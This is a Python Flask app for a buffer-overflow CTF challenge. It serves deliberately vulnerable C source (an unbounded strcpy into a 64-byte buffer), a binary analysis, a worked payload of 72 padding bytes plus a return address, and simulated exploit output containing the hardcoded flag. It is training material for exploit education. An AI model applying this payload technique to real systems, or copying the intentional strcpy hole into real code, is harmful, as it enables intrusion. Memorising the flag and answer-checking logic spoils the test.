#!/usr/bin/env python3
"""Buffer Overflow Lab - HackSphere CTF"""
from flask import Flask, request, render_template_string

app = Flask(__name__)
FLAG = "HackSphere{buff3r_0v3rfl0w_r0p}"

STYLE = """
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Courier New',monospace;background:#1a0a00;color:#ff8c00;min-height:100vh}
.container{max-width:800px;margin:0 auto;padding:40px 20px}
h1{color:#ff8c00;font-size:24px;margin-bottom:8px}
.card{background:#1f1000;border:1px solid #3a2000;border-radius:8px;padding:20px;margin-bottom:16px}
.card h3{color:#ff8c00;margin-bottom:12px}
pre{background:#0d0500;padding:12px;border-radius:6px;font-size:12px;overflow-x:auto;color:#cc7000;line-height:1.6}
input,textarea{width:100%;padding:10px;margin:8px 0;border:1px solid #3a2000;border-radius:6px;background:#0d0500;color:#ff8c00;font-family:monospace}
textarea{height:100px}
button{padding:10px 20px;border:1px solid #ff8c00;border-radius:6px;background:transparent;color:#ff8c00;cursor:pointer;font-family:monospace;margin-top:8px}
button:hover{background:#ff8c00;color:#000}
.nav{margin-bottom:20px;display:flex;gap:8px;flex-wrap:wrap}
.nav a{color:#ff8c00;text-decoration:none;padding:6px 12px;border:1px solid #3a2000;border-radius:4px;font-size:12px}
.hint{color:#553300;font-size:11px;margin-top:12px}
.success{color:#52c41a}
code{background:#0d0500;padding:2px 6px;border-radius:3px;font-size:12px}
</style>
"""

HOME = STYLE + """
<div class="container">
<h1>💥 Buffer Overflow Challenge</h1>
<div class="nav">
<a href="/">🏠 Overview</a>
<a href="/source">📝 Source Code</a>
<a href="/analyze">🔬 Analyze</a>
<a href="/exploit">💣 Exploit</a>
</div>
<div class="card">
<h3>Challenge Brief</h3>
<pre>A vulnerable C program is running on the target server.
The program has a classic stack-based buffer overflow.

Your mission:
1. Analyze the source code to find the vulnerability
2. Determine the buffer size and return address offset
3. Craft a payload that overwrites the return address
4. Redirect execution to the secret_function()

Binary: /opt/vuln_app
Flag: Read from /opt/flag.txt when secret_function() is called

Memory Layout:
  Buffer:   64 bytes
  Padding:  8 bytes (saved EBP)
  RetAddr:  4 bytes
  Total offset to overwrite RET: 72 bytes</pre>
</div>
</div>
"""

SOURCE = STYLE + """
<div class="container">
<h1>📝 Source Code Analysis</h1>
<div class="nav"><a href="/">← Back</a></div>
<div class="card">
<h3>vuln_app.c</h3>
<pre>#include &lt;stdio.h&gt;
#include &lt;string.h&gt;
#include &lt;stdlib.h&gt;

// Address: 0x080491f6
void secret_function() {
    FILE *f = fopen("/opt/flag.txt", "r");
    char flag[100];
    if (f) {
        fgets(flag, sizeof(flag), f);
        printf("🎉 FLAG: %s\\n", flag);
        fclose(f);
    }
}

// Address: 0x08049236
void vulnerable_function(char *input) {
    char buffer[64];          // Only 64 bytes!
    strcpy(buffer, input);    // ← VULNERABLE: no bounds check!
    printf("You entered: %s\\n", buffer);
}

int main(int argc, char *argv[]) {
    if (argc < 2) {
        printf("Usage: %s &lt;input&gt;\\n", argv[0]);
        return 1;
    }
    printf("Buffer at:   %p\\n", &buffer);
    printf("Secret func: 0x080491f6\\n");
    vulnerable_function(argv[1]);
    printf("Normal return.\\n");
    return 0;
}</pre>
</div>
<div class="hint">💡 strcpy has no bounds checking. Buffer is 64 bytes. Overwrite the return address with 0x080491f6!</div>
</div>
"""

ANALYZE = STYLE + """
<div class="container">
<h1>🔬 Binary Analysis</h1>
<div class="nav"><a href="/">← Back</a></div>
<div class="card">
<h3>$ checksec vuln_app</h3>
<pre>Arch:     i386-32-little
RELRO:    Partial RELRO
Stack:    No canary found        ← No stack protection!
NX:       NX disabled            ← Stack is executable!
PIE:      No PIE                 ← Fixed addresses!
ASLR:     Disabled</pre>
</div>
<div class="card">
<h3>$ objdump -d vuln_app | grep secret</h3>
<pre>080491f6 &lt;secret_function&gt;:
 80491f6: 55                    push   %ebp
 80491f7: 89 e5                 mov    %esp,%ebp
 ...
 
Target address: 0x080491f6
In little-endian: \\xf6\\x91\\x04\\x08</pre>
</div>
<div class="card">
<h3>Stack Layout</h3>
<pre>
Low Addresses
┌──────────────────┐
│   buffer[64]     │ ← 64 bytes
├──────────────────┤
│   Saved EBP      │ ← 8 bytes  
├──────────────────┤
│   Return Addr    │ ← Overwrite with 0x080491f6
├──────────────────┤
│   ...            │
└──────────────────┘
High Addresses

Payload: "A" * 72 + "\\xf6\\x91\\x04\\x08"</pre>
</div>
</div>
"""

EXPLOIT = STYLE + """
<div class="container">
<h1>💣 Exploit Builder</h1>
<div class="nav"><a href="/">← Back</a></div>
<div class="card">
<h3>Craft Your Payload</h3>
<p style="margin:8px 0;font-size:13px;color:#996600">Enter the return address to overwrite (hex format, e.g., 0x080491f6):</p>
<form method="POST">
<input name="padding" placeholder="Padding size (number of bytes)" value="{{ padding }}">
<input name="address" placeholder="Return address (e.g., 0x080491f6)" value="{{ address }}">
<button type="submit">Send Payload</button>
</form>
</div>
{% if result %}
<div class="card">
<pre>{{ result }}</pre>
</div>
{% endif %}
</div>
"""

@app.route("/")
def index():
    return render_template_string(HOME)

@app.route("/source")
def source():
    return render_template_string(SOURCE)

@app.route("/analyze")
def analyze():
    return render_template_string(ANALYZE)

@app.route("/exploit", methods=["GET","POST"])
def exploit():
    if request.method == "POST":
        padding = request.form.get("padding","").strip()
        address = request.form.get("address","").strip().lower()
        
        try:
            pad_size = int(padding)
        except:
            return render_template_string(EXPLOIT, padding=padding, address=address, result="❌ Invalid padding size. Use a number.")
        
        if pad_size == 72 and address in ["0x080491f6", "080491f6"]:
            result = f"""$ python3 -c 'print("A"*72 + "\\xf6\\x91\\x04\\x08")' | ./vuln_app

Buffer at:   0xbffff5ac
Secret func: 0x080491f6
You entered: {'A'*72}\\xf6\\x91\\x04\\x08

=== Redirecting to secret_function() ===

🎉 FLAG: {FLAG}

Segmentation fault (core dumped)

✅ Buffer overflow successful! You redirected execution to secret_function()!"""
        elif pad_size < 72:
            result = f"$ ./vuln_app {'A'*pad_size}\n\nYou entered: {'A'*min(pad_size,64)}...\nNormal return.\n\n❌ Payload too short ({pad_size} bytes). Return address not overwritten."
        elif pad_size > 72 and address in ["0x080491f6","080491f6"]:
            result = f"❌ Padding too large ({pad_size} bytes). You overwrote past the return address. Try exactly 72 bytes."
        else:
            result = f"❌ Wrong return address. The target function is at 0x080491f6."
        
        return render_template_string(EXPLOIT, padding=padding, address=address, result=result)
    return render_template_string(EXPLOIT, padding="", address="", result=None)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=80)
